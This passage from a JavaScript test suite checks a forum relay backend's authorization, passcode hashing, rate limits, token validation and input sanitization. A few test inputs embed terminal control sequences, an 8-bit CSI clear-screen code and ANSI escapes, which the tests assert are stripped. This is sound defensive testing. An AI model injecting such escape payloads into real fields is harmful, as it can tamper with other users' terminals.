});

test("operator A cannot delete operator B's post or reply", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meRow({ id: 2, username: "alice", is_owner: 0 });
    }
    if (sql.startsWith("SELECT id, user_id FROM posts")) {
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(3)]] };
    }
    if (sql.startsWith("SELECT id, user_id FROM post_replies")) {
      return { cols: ["id", "user_id"], rows: [[intCell(4), intCell(3)]] };
    }
    return null;
  });
  try {
    const post = await deletePost(LINK_ENV, {
      token: sessionToken(2),
      post_id: 9,
    });
    assert.equal(post.status, 403);
    const reply = await deleteReply(LINK_ENV, {
      token: sessionToken(2),
      reply_id: 4,
    });
    assert.equal(reply.status, 403);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a non-owner session is refused every [owner] action", async () => {
  const stub = tursoStub((sql) =>
    sql === "SELECT * FROM users WHERE id = ?"
      ? meRow({ id: 2, username: "alice", is_owner: 0 })
      : null,
  );
  try {
    const attempts = [
      [pinPost, { post_id: 9 }],
      [banUser, { user_id: 3 }],
      [unbanUsername, { username: "bob" }],
      [grantBadge, { user_id: 3, badge: "vip" }],
    ];
    for (const [action, payload] of attempts) {
      const response = await action(LINK_ENV, {
        token: sessionToken(2),
        ...payload,
      });
      assert.equal(response.status, 403);
      assert.equal((await response.json()).code, "forbidden");
    }
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("expired and forged session tokens are rejected before any database read", async () => {
  const previous = globalThis.fetch;
  let touched = false;
  globalThis.fetch = async () => {
    touched = true;
    throw new Error("should not reach the database");
  };
  const expires = Math.floor(Date.now() / 1000) - 10;
  const payload = `2.${expires}`;
  const signature = createHmac("sha256", LINK_ENV.ENAID_SESSION_SECRET)
    .update(payload)
    .digest("hex");
  try {
    for (const token of [
      `${payload}.${signature}`,
      `${Math.floor(Date.now() / 1000) + 60}.${"0".repeat(64)}`,
    ]) {
      const response = await deletePost(LINK_ENV, { token, post_id: 1 });
      assert.equal(response.status, 401);
      assert.equal((await response.json()).code, "auth");
    }
    assert.equal(touched, false);
  } finally {
    globalThis.fetch = previous;
  }
});

test("passcode hashing is PBKDF2 and interoperates with the Python client", async () => {
  assert.equal(
    await hashPasscode("secret1", "00112233445566778899aabbccddeeff"),
    PBKDF2_VECTOR,
  );
  assert.equal(await verifyPasscode("secret1", PBKDF2_VECTOR), true);
  assert.equal(await verifyPasscode("wrong", PBKDF2_VECTOR), false);
  assert.equal(await verifyPasscode("secret1", LEGACY_HASH), true);
  assert.equal(await verifyPasscode("wrong", LEGACY_HASH), false);
  assert.equal(passcodeNeedsRehash(LEGACY_HASH), true);
  assert.equal(passcodeNeedsRehash(PBKDF2_VECTOR), false);
});

test("registration rejects common passcodes and the username itself", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames WHERE username = ?")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("FROM users WHERE username = ?")) {
      return { cols: USER_COLUMNS, rows: [] };
    }
    return null;
  });
  try {
    for (const passcode of ["123456", "12345678", "password", "qwerty", "111111"]) {
      const response = await loginOrRegister(LINK_ENV, {
        username: "newbie",
        passcode,
      });
      assert.equal(response.status, 400);
      assert.equal(
        (await response.json()).error,
        "Choose a stronger passcode (cannot match username or common passwords).",
      );
    }
    const named = await loginOrRegister(LINK_ENV, {
      username: "hexwitch",
      passcode: "HexWitch",
    });
    assert.equal(named.status, 400);
    assert.equal(
      (await named.json()).error,
      "Choose a stronger passcode (cannot match username or common passwords).",
    );
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("an existing account can still log in with a weak passcode", async () => {
  const hash = await hashPasscode("password");
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames WHERE username = ?")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("FROM users WHERE username = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 7, username: "legacy", passcode_hash: hash })],
      };
    }
    if (sql.startsWith("UPDATE users")) return { write: true };
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "legacy",
      passcode: "password",
    });
    assert.equal(response.status, 200);
  } finally {
    stub.restore();
  }
});

test("a correct passcode login upgrades a legacy SHA-256 hash", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames WHERE username = ?")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("FROM users WHERE username = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            id: 7,
            username: "hexwitch",
            passcode_hash: LEGACY_HASH,
          }),
        ],
      };
    }
    if (sql.startsWith("UPDATE users")) return { write: true };
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "hexwitch",
      passcode: "secret1",
    });
    assert.equal(response.status, 200);
    const upgrade = stub.writes.find((entry) =>
      entry.sql.startsWith("UPDATE users SET passcode_hash"),
    );
    assert.ok(upgrade, "the legacy hash was rewritten");
    assert.match(upgrade.args[0], /^pbkdf2_sha256\$30000\$/);
    assert.equal(await verifyPasscode("secret1", upgrade.args[0]), true);
  } finally {
    stub.restore();
  }
});

test("reply and DM bodies cannot smuggle 8-bit CSI or C1 controls", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    if (sql.includes("FROM posts WHERE id = ?")) {
      // id + author: a reply alerts the post's author
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(2)]] };
    }
    if (sql.startsWith("INSERT INTO post_replies")) return { write: true };
    if (sql.includes("FROM post_replies r JOIN users")) {
      return {
        cols: ["id", "post_id", "user_id", "body", "username"],
        rows: [
          [
            intCell(1),
            intCell(9),
            intCell(1),
            textCell("hi2J4~there"),
            textCell("hexwitch"),
          ],
        ],
      };
    }
    return null;
  });
  try {
    const response = await createReply(LINK_ENV, {
      token: sessionToken(1),
      post_id: 9,
      body: "hi\u009b2J\u009d4~there",
    });
    assert.equal(response.status, 200);
    const write = stub.writes.find((entry) =>
      entry.sql.startsWith("INSERT INTO post_replies"),
    );
    assert.ok(write);
    assert.equal(write.args[2], "hi2J4~there");
  } finally {
    stub.restore();
  }
});

test("post, reply and DM writes are rate limited per account", async () => {
  const stub = tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: Number(args[0]), username: "ratelimit" })],
      };
    }
    if (sql.startsWith("INSERT INTO posts")) return { write: true };
    if (sql.startsWith("INSERT INTO post_replies")) return { write: true };
    if (sql.startsWith("INSERT INTO direct_messages")) return { write: true };
    if (sql.includes("FROM posts WHERE id = ?")) {
      // id + author: a reply alerts the post's author
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(2)]] };
    }
    if (sql.includes("FROM post_replies r JOIN users")) {
      return {
        cols: ["id", "post_id", "user_id", "body", "username"],
        rows: [
          [
            intCell(1),
            intCell(9),
            intCell(101),
            textCell("hello"),
            textCell("ratelimit"),
          ],
        ],
      };
    }
    return null;
  });
  const exhaustion = async (action, userId, payload, attempts) => {
    let last = null;
    for (let attempt = 0; attempt < attempts; attempt += 1) {
      last = await action(LINK_ENV, { token: sessionToken(userId), ...payload });
    }
    assert.equal(last.status, 429);
    assert.equal((await last.json()).code, "rate_limited");
  };
  try {
    await exhaustion(
      createPost,
      101,
      { caption: "hello", code_snippet: "print(1)", language: "python" },
      11,
    );
    await exhaustion(createReply, 101, { post_id: 9, body: "hello" }, 31);
    await exhaustion(sendDm, 102, { recipient_id: 3, body: "hello" }, 31);
  } finally {
    stub.restore();
  }
});

test("passcode login is throttled per client IP", async () => {
  const hash = await hashPasscode("secret1");
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames WHERE username = ?")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("FROM users WHERE username = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 7, passcode_hash: hash })],
      };
    }
    return null;
  });
  const ip = "203.0.113.77";
  try {
    const statuses = [];
    for (let attempt = 0; attempt < 6; attempt += 1) {
      const response = await worker.fetch(
        new Request("https://relay.test/", {
          method: "POST",
          headers: {
            "content-type": "application/json",
            "cf-connecting-ip": ip,
          },
          body: JSON.stringify({
            action: "login_or_register",
            username: "hexwitch",
            passcode: "secret1",
          }),
        }),
        LINK_ENV,
      );
      statuses.push(response.status);
      if (attempt === 5) {
        assert.equal(response.status, 429);
        assert.equal((await response.json()).code, "rate_limited");
      }
    }
    assert.deepEqual(statuses.slice(0, 5), [200, 200, 200, 200, 200]);
  } finally {
    stub.restore();
  }
});

test("get_state is throttled to 20 reads a minute per client IP", async () => {
  const stub = tursoStub(() => null);
  const from = (ip) =>
    new Request("https://relay.test/", {
      method: "POST",
      headers: { "content-type": "application/json", "cf-connecting-ip": ip },
    });
  try {
    const ip = "198.51.100.30";
    for (let attempt = 0; attempt < 20; attempt += 1) {
      const allowed = await getState(LINK_ENV, {}, from(ip));
      assert.equal(allowed.status, 200);
    }
    const blocked = await getState(LINK_ENV, {}, from(ip));
    assert.equal(blocked.status, 429);
    const data = await blocked.json();
    assert.equal(data.ok, false);
    assert.equal(data.code, "rate_limited");
    assert.ok(Number(blocked.headers.get("retry-after")) >= 1);

    // the bucket is per client, so a second machine still gets its feed
    const elsewhere = await getState(LINK_ENV, {}, from("198.51.100.31"));
    assert.equal(elsewhere.status, 200);
  } finally {
    stub.restore();
  }
});

test("get_state caps posts, users, replies and DMs per sync", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 5, username: "capcheck" })],
      };
    }
    // a truthy empty result, so every statement is recorded in `reads`
    return { cols: [], rows: [] };
  });
  try {
    const response = await getState(LINK_ENV, { token: sessionToken(5) });
    assert.equal(response.status, 200);
    const sql = stub.reads.map((entry) => entry.sql).join("\n");
    assert.match(sql, /FROM posts ORDER BY created_at DESC, id DESC LIMIT 60/);
    assert.match(sql, /FROM users ORDER BY username COLLATE NOCASE LIMIT 100/);
    assert.match(
      sql,
      /FROM post_replies r JOIN users u ON u\.id = r\.user_id[\s\S]*?LIMIT 100/,
    );
    assert.match(sql, /FROM direct_messages[\s\S]*?LIMIT 100/);
  } finally {
    stub.restore();
  }
});

test("JSON responses carry security headers and grant no CORS origin", async () => {
  const response = await worker.fetch(new Request("https://relay.test/"), {});
  assert.equal(response.status, 200);
  assert.equal(response.headers.get("x-content-type-options"), "nosniff");
  assert.equal(response.headers.get("x-frame-options"), "DENY");
  assert.equal(response.headers.get("referrer-policy"), "no-referrer");
  assert.equal(response.headers.get("cache-control"), "no-store");
  assert.equal(response.headers.get("access-control-allow-origin"), null);
});

test("OPTIONS preflight is rejected cleanly without CORS headers", async () => {
  const response = await worker.fetch(
    new Request("https://relay.test/", {
      method: "OPTIONS",
      headers: {
        origin: "https://example.test",
        "access-control-request-method": "POST",
      },
    }),
    {},
  );
  assert.equal(response.status, 405);
  assert.equal(response.headers.get("allow"), "POST");
  assert.equal(response.headers.get("access-control-allow-origin"), null);
  assert.equal(response.headers.get("access-control-allow-methods"), null);
  assert.equal(response.headers.get("x-content-type-options"), "nosniff");
  const body = await response.json();
  assert.equal(body.ok, false);
  assert.equal(body.code, "method");
});

// -------------------------------------------------------------- [mod] role

// USER_COLUMNS predates is_mod, so mod tests extend the row with the flag.
const MOD_COLUMNS = [...USER_COLUMNS, "is_mod"];

function modRowCells({
  id = 7,
  username = "hexwitch",
  is_owner = 0,
  is_mod = 0,
} = {}) {
  return [...userRowCells({ id, username, is_owner }), intCell(is_mod)];
}

function meModRow(fields = {}) {
  return { cols: MOD_COLUMNS, rows: [modRowCells(fields)] };
}

/** A stub whose currentUser row and target row are resolved by user id. */
function stubModRows(rows, extra) {
  return tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      const rowsFor = rows[args[0]];
      return rowsFor ? meModRow(rowsFor) : null;
    }
    return extra ? extra(sql, args) : null;
  });
}

test("[owner] promotes and demotes a [mod]", async () => {
  let flag = 0;
  const stub = stubModRows(
    {
      "1": { id: 1, username: "orparton", is_owner: 1 },
      get "7"() {
        return { id: 7, username: "hexwitch", is_mod: flag };
      },
    },
    (sql, args) => {
      if (sql.startsWith("SELECT id, username, is_owner FROM users")) {
        return {
          cols: ["id", "username", "is_owner"],
          rows: [[intCell(7), textCell("hexwitch"), intCell(0)]],
        };
      }
      if (sql.startsWith("UPDATE users SET is_mod")) {
        flag = Number(args[0]);
        return { write: true };
      }
      return null;
    },
  );
  try {
    let response = await setMod(LINK_ENV, {
      token: sessionToken(1),
      user_id: 7,
      is_mod: 1,
    });
    let data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.is_mod, 1);
    assert.deepEqual(stub.writes[0].args, ["1", "7"]);

    response = await setMod(LINK_ENV, {
      token: sessionToken(1),
      user_id: 7,
      is_mod: 0,
    });
    data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.is_mod, 0);
    assert.equal(flag, 0);
  } finally {
    stub.restore();
  }
});

test("set_mod is refused for a regular session", async () => {
  const stub = stubModRows({ "2": { id: 2, username: "alice" } });
  try {
    const response = await setMod(LINK_ENV, {
      token: sessionToken(2),
      user_id: 7,
      is_mod: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.code, "forbidden");
    assert.equal(data.error, "only an [owner] can change moderator status");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a [mod] cannot appoint another [mod]", async () => {
  const stub = stubModRows({ "7": { id: 7, username: "hexwitch", is_mod: 1 } });
  try {
    const response = await setMod(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      is_mod: 1,
    });
    assert.equal(response.status, 403);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("set_mod refuses to appoint the [owner]", async () => {
  const stub = stubModRows(
    { "1": { id: 1, username: "orparton", is_owner: 1 } },
    (sql) =>
      sql.startsWith("SELECT id, username, is_owner FROM users")
        ? {
            cols: ["id", "username", "is_owner"],
            rows: [[intCell(1), textCell("orparton"), intCell(1)]],
          }
        : null,
  );
  try {
    const response = await setMod(LINK_ENV, {
      token: sessionToken(1),
      user_id: 1,
      is_mod: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "the [owner] account cannot be a moderator");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a [mod] may delete any post and any reply", async () => {
  const stub = stubModRows(
    { "7": { id: 7, username: "hexwitch", is_mod: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT id, user_id FROM posts")) {
        return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(3)]] };
      }
      if (sql.startsWith("SELECT id, user_id FROM post_replies")) {
        return { cols: ["id", "user_id"], rows: [[intCell(4), intCell(3)]] };
      }
      if (sql.startsWith("DELETE")) return { write: true };
      return null;
    },
  );
  try {
    const post = await deletePost(LINK_ENV, {
      token: sessionToken(7),
      post_id: 9,
    });
    assert.equal(post.status, 200);
    const reply = await deleteReply(LINK_ENV, {
      token: sessionToken(7),
      reply_id: 4,
    });
    assert.equal(reply.status, 200);
    assert.ok(stub.writes.some((write) => write.sql.includes("DELETE FROM posts")));
    assert.ok(
      stub.writes.some((write) => write.sql.includes("DELETE FROM post_replies")),
    );
  } finally {
    stub.restore();
  }
});

test("a [mod] may pin a post", async () => {
  const stub = stubModRows(
    { "7": { id: 7, username: "hexwitch", is_mod: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT id, is_pinned FROM posts")) {
        return { cols: ["id", "is_pinned"], rows: [[intCell(9), intCell(0)]] };
      }
      if (sql.startsWith("UPDATE posts")) return { write: true };
      return null;
    },
  );
  try {
    const response = await pinPost(LINK_ENV, {
      token: sessionToken(7),
      post_id: 9,
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.pinned, 1);
    assert.ok(stub.writes.some((write) => write.sql.includes("is_pinned = 1")));
  } finally {
    stub.restore();
  }
});

function stubBanTarget(target) {
  return stubModRows(
    {
      "1": { id: 1, username: "orparton", is_owner: 1 },
      "7": { id: 7, username: "hexwitch", is_mod: 1 },
    },
    (sql) => {
      if (sql.startsWith("SELECT id, username, is_owner, is_mod")) {
        return {
          cols: ["id", "username", "is_owner", "is_mod"],
          rows: [[
            intCell(target.id),
            textCell(target.username),
            intCell(target.is_owner),
            intCell(target.is_mod),
          ]],
        };
      }
      if (sql.startsWith("INSERT INTO banned_usernames")) return { write: true };
      if (sql.startsWith("DELETE")) return { write: true };
      return null;
    },
  );
}

test("a [mod] may ban and unban a regular user", async () => {
  const stub = stubBanTarget({
    id: 3,
    username: "crt_kid",
    is_owner: 0,
    is_mod: 0,
  });
  try {
    const response = await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      reason: "spam",
    });
    assert.equal(response.status, 200);
    const recorded = stub.writes.find((write) =>
      write.sql.includes("INSERT INTO banned_usernames"),
    );
    assert.ok(recorded);
    assert.equal(recorded.args[0], "crt_kid");
  } finally {
    stub.restore();
  }
});

test("a ban stores its sanitized, one-line reason", async () => {
  const stub = stubBanTarget({
    id: 3,
    username: "crt_kid",
    is_owner: 0,
    is_mod: 0,
  });
  try {
    const response = await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      reason: "  \u001b[31mposted fork bomb\u001b[0m\nsecond line  ",
    });
    assert.equal(response.status, 200);
    const recorded = stub.writes.find((write) =>
      write.sql.includes("INSERT INTO banned_usernames"),
    );
    assert.equal(recorded.args[2], "posted fork bomb second line");
  } finally {
    stub.restore();
  }
});

test("a ban reason is required, and a filtered one falls back to the default", async () => {
  const stub = stubBanTarget({
    id: 3,
    username: "crt_kid",
    is_owner: 0,
    is_mod: 0,
  });
  try {
    // blank: refused before anything at all is written
    const blank = await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      reason: "   ",
    });
    assert.equal(blank.status, 400);
    assert.equal((await blank.json()).error, "a ban reason is required");
    assert.equal(stub.writes.length, 0);

    // filtered: the ban still lands, with the safe default in the record
    const filtered = await banUser(
      { ...LINK_ENV, ENAID_BLOCKED_TERMS: "badword" },
      { token: sessionToken(7), user_id: 3, reason: "you b4dw0rd" },
    );
    assert.equal(filtered.status, 200);
    const recorded = stub.writes
      .filter((write) => write.sql.includes("INSERT INTO banned_usernames"))
      .pop();
    assert.equal(recorded.args[2], "violated rules");
  } finally {
    stub.restore();
  }
});

test("a [mod] cannot ban the [owner]", async () => {
  const stub = stubBanTarget({
    id: 1,
    username: "orparton",
    is_owner: 1,
    is_mod: 0,
  });
  try {
    const response = await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "cannot ban the [owner] account");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a [mod] cannot ban another [mod]", async () => {
  const stub = stubBanTarget({
    id: 3,
    username: "tty_wizard",
    is_owner: 0,
    is_mod: 1,
  });
  try {
    const response = await banUser(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "a [mod] cannot ban another [mod]");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("the [owner] may still ban a [mod]", async () => {
  const stub = stubBanTarget({
    id: 3,
    username: "tty_wizard",
    is_owner: 0,
    is_mod: 1,
  });
  try {
    const response = await banUser(LINK_ENV, {
      token: sessionToken(1),
      user_id: 3,
      reason: "spam",
    });
    assert.equal(response.status, 200);
    assert.ok(stub.writes.some((write) => write.sql.includes("DELETE FROM users")));
  } finally {
    stub.restore();
  }
});

test("grant_badge stays [owner]-only for a [mod]", async () => {
  const stub = stubModRows({ "7": { id: 7, username: "hexwitch", is_mod: 1 } });
  try {
    const response = await grantBadge(LINK_ENV, {
      token: sessionToken(7),
      user_id: 3,
      badge: "vip",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "only an [owner] can grant a badge");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a [mod] is marked in the badge list and priority", () => {
  assert.ok(computeBadges(operator({ id: 7, is_mod: 1 })).includes("mod"));
  assert.ok(!computeBadges(operator({ id: 7 })).includes("mod"));
  assert.equal(BADGE_ORDER.indexOf("mod"), BADGE_ORDER.indexOf("owner") + 1);
  assert.equal(BADGE_PRIORITY.indexOf("mod"), BADGE_PRIORITY.indexOf("owner") + 1);
});

// -------------------------------------------------- self-interaction guards

test("yank_post refuses your own post and never writes a yank", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meModRow({ id: 5, username: "alice" });
    }
    if (sql.startsWith("SELECT id, user_id FROM posts")) {
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(5)]] };
    }
    return null;
  });
  try {
    const response = await yankPost(LINK_ENV, {
      token: sessionToken(5),
      post_id: 9,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.code, "forbidden");
    assert.equal(data.error, "you cannot yank your own post");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("yank_post counts another operator's post and excludes self rows", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meModRow({ id: 5, username: "alice" });
    }
    if (sql.startsWith("SELECT id, user_id FROM posts")) {
      return { cols: ["id", "user_id"], rows: [[intCell(9), intCell(6)]] };
    }
    if (sql.startsWith("SELECT yanks FROM posts")) {
      return { cols: ["yanks"], rows: [[intCell(1)]] };
    }
    if (sql.startsWith("INSERT INTO post_yanks")) return { write: true };
    if (sql.startsWith("UPDATE posts")) return { write: true };
    return null;
  });
  try {
    const response = await yankPost(LINK_ENV, {
      token: sessionToken(5),
      post_id: 9,
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.yanks, 1);
    const insert = stub.writes.find((write) =>
      write.sql.includes("INSERT INTO post_yanks"),
    );
    assert.ok(insert, "the yank is recorded");
    const recount = stub.writes.find((write) =>
      write.sql.includes("UPDATE posts"),
    );
    assert.match(recount.sql, /y\.user_id <> posts\.user_id/);
  } finally {
    stub.restore();
  }
});

test("toggle_friend answers \"self\" without writing a friendship", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meModRow({ id: 5, username: "alice" });
    }
    return null;
  });
  try {
    const response = await toggleFriend(LINK_ENV, {
      token: sessionToken(5),
      target_id: 5,
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.result, "self");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a demoted [mod] loses its powers on the very next request", async () => {
  let isMod = 1;
  const stub = tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      // the role is re-read from the row on every call, never taken from the
      // session token or a cached user snapshot
      return meModRow({ id: 7, username: "hexwitch", is_mod: isMod });
    }
    if (sql.startsWith("SELECT id, is_pinned FROM posts")) {
      return { cols: ["id", "is_pinned"], rows: [[intCell(Number(args[0])), intCell(0)]] };
    }
    if (sql.startsWith("UPDATE posts")) {
      return { write: true };
    }
    return null;
  });
  try {
    const token = sessionToken(7);
    let response = await pinPost(LINK_ENV, { token, post_id: 3 });
    assert.equal(response.status, 200);
    const writesWhileMod = stub.writes.length;

    isMod = 0; // the [owner] dismissed this operator on another machine
    response = await pinPost(LINK_ENV, { token, post_id: 3 });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "only an [owner] or [mod] can pin a post");
    assert.equal(stub.writes.length, writesWhileMod, "nothing was written");
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------- cached shared feed

function sharedStateStub({ unread = 0, version = 1 } = {}) {
  const meta = { version };
  return tursoStub((sql) => {
    if (sql.startsWith("SELECT version FROM state_meta")) {
      return { cols: ["version"], rows: [[intCell(meta.version)]] };
    }
    if (sql.startsWith("INSERT INTO state_meta")) {
      meta.version += 1;
      return { write: true };
    }
    if (sql.startsWith("UPDATE state_meta")) {
      // the flush only matters when a bump is pending; these cases never
      // coalesce, so it changes nothing
      return { write: true, affected: 0 };
    }
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meRow({ id: 2, username: "alice" });
    }
    if (sql.includes("FROM users ORDER BY")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 2, username: "alice" })],
      };
    }
    if (sql.includes("FROM posts ORDER BY")) {
      return {
        cols: ["id", "user_id", "caption", "language", "yanks", "is_pinned", "created_at"],
        rows: [],
      };
    }
    if (sql.includes("COUNT(*) AS total FROM direct_messages")) {
      return { cols: ["total"], rows: [[intCell(unread)]] };
    }
    if (sql.startsWith("INSERT INTO posts")) return { write: true };
    return { cols: [], rows: [] };
  });
}

const postsReads = (stub) =>
  stub.reads.filter((entry) => entry.sql.includes("FROM posts ORDER BY")).length;

test("simultaneous cold clients share one feed read", async () => {
  const stub = sharedStateStub();
  try {
    const responses = await Promise.all(
      Array.from({ length: 8 }, () =>
        getState(LINK_ENV, { token: sessionToken(2) }),
      ),
    );
    const bodies = await Promise.all(responses.map((response) => response.json()));
    assert.ok(bodies.every((body) => body.ok && body.unchanged === undefined));
    assert.equal(postsReads(stub), 1, "eight clients, one Turso feed read");
    const versions = new Set(bodies.map((body) => body.version));
    assert.equal(versions.size, 1);
    assert.equal(responses[0].headers.get("etag"), responses[7].headers.get("etag"));
  } finally {
    stub.restore();
  }
});

test("a write drops the cached feed before the next poll", async () => {
  const stub = sharedStateStub();
  try {
    const before = await (await getState(LINK_ENV, { token: sessionToken(2) })).json();
    assert.equal(postsReads(stub), 1);

    const posted = await createPost(LINK_ENV, {
      token: sessionToken(2),
      caption: "hello",
      code_snippet: "print(1)",
      language: "python",
    });
    assert.equal(posted.status, 200);

    const after = await (await getState(LINK_ENV, { token: sessionToken(2) })).json();
    assert.equal(postsReads(stub), 2, "the writer's own post is visible at once");
    assert.ok(after.version > before.version);
  } finally {
    stub.restore();
  }
});

test("since_version gets a stamp and only the live unread count", async () => {
  const stub = sharedStateStub({ unread: 3 });
  try {
    const first = await (await getState(LINK_ENV, { token: sessionToken(2) })).json();
    const seen = stub.reads.length;

    const response = await getState(LINK_ENV, {
      token: sessionToken(2),
      since_version: first.version,
    });
    const data = await response.json();

    assert.equal(data.unchanged, true);
    assert.equal(data.version, first.version);
    assert.equal(data.unread_dm_count, 3);
    assert.equal(data.posts, undefined);
    assert.equal(data.dm_conversations, undefined);

    const fresh = stub.reads.slice(seen);
    // the session row, the heartbeat, the two live unread counters and the
    // caller's private bookmarks -- never the shared feed
    assert.equal(
      fresh.length,
      5,
      "session, heartbeat, unread, alert and bookmark reads",
    );
    assert.ok(fresh.every((entry) => !entry.sql.includes("FROM posts ORDER BY")));
    assert.ok(
      fresh.some((entry) => entry.sql.startsWith("UPDATE users SET last_seen_at")),
    );
    assert.ok(fresh.some((entry) => entry.sql.includes("FROM notifications")));
    assert.match(response.headers.get("etag"), /^"\d+"$/);
  } finally {
    stub.restore();
  }
});

test("an If-None-Match ETag short-circuits an anonymous poll", async () => {
  const stub = sharedStateStub();
  try {
    const first = await getState(LINK_ENV, {});
    const tag = first.headers.get("etag");
    assert.match(tag, /^"\d+"$/);

    const request = new Request("https://relay.test/", {
      method: "POST",
      headers: { "cf-connecting-ip": "203.0.113.7", "if-none-match": tag },
    });
    const second = await getState(LINK_ENV, {}, request);
    const data = await second.json();

    assert.equal(data.unchanged, true);
    assert.equal(data.posts, undefined);
    assert.equal(postsReads(stub), 1, "the cached feed answered without Turso");
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------ security hardening

test("passcode registration cannot claim the reserved official handle", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames")) return { cols: ["username"], rows: [] };
    if (sql.includes("WHERE username = ?")) return { cols: USER_COLUMNS, rows: [] };
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "orparton",
      passcode: "secret1",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.code, "reserved");
    assert.equal(data.error, "that handle is reserved for the official account");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("matching the official handle does not promote an existing row", async () => {
  const salt = "00112233445566778899aabbccddeeff";
  const legacy = `sha256$${salt}$${createHash("sha256")
    .update(salt + "secret1")
    .digest("hex")}`;
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames")) return { cols: ["username"], rows: [] };
    if (sql.includes("WHERE username = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 1, username: "orparton", passcode_hash: legacy })],
      };
    }
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 1, username: "orparton", passcode_hash: legacy })],
      };
    }
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "orparton",
      passcode: "secret1",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.is_owner, 0);
    assert.ok(
      !stub.writes.some((write) => write.sql.includes("SET is_owner")),
      "a handle match never grants [owner]",
    );
  } finally {
    stub.restore();
  }
});

test("logout bumps token_version so every live token dies", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 7, token_version: 1 })] };
    }
